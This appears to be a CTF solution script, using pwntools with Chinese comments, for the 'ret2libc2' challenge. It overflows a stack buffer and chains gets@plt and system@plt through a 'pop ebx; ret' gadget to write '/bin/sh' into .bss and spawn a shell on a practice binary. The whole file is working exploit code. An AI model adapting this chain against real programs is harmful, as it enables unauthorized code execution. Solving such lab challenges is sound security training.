#!/usr/bin/env python3
"""ret2libc2 —— system 在，"/bin/sh" 不在。

思路：先用一次 gets 把 "/bin/sh" 写进 .bss 的 buf2，再调 system(buf2)。
两次调用要串成一条链，中间用 "pop; ret" 把 gets 的参数顶掉：
    [gets@plt][pop ebx; ret][buf2][system@plt][0xdeadbeef][buf2]
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import ROP, flat, log, p32

from common import load, launch, need, prove

BIN = "challenges/ret2libc2/ret2libc2"
RET_OFFSET = 0x6C + 4


def main() -> int:
    elf = load(BIN)
    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    buf2 = elf.symbols["buf2"]
    pop_ret = ROP(elf).find_gadget(["pop ebx", "ret"])[0]
    need("gets@plt", gets_plt, 0x08048460)
    need("system@plt", system_plt, 0x08048490)
    need("buf2", buf2, 0x0804A080)
    log.info("gets@plt = %#x, system@plt = %#x, buf2 = %#x", gets_plt, system_plt, buf2)
    log.info("用来顶掉 gets 参数的 gadget：pop ebx; ret @ %#x", pop_ret)

    payload = flat(
        b"A" * RET_OFFSET,
        gets_plt, pop_ret, buf2,          # gets(buf2)
        system_plt, 0xDEADBEEF, buf2,     # system(buf2)
    )
    log.info("payload 长度 %d 字节；随后再把 \"/bin/sh\" 喂给链上的 gets", len(payload))

    sh = launch(BIN)
    sh.recvuntil(b"What do you think ?")
    sh.sendline(payload)
    sh.sendline(b"/bin/sh")               # 由链上的 gets(buf2) 接收
    return 0 if prove(sh) else 1


if __name__ == "__main__":
    raise SystemExit(main())
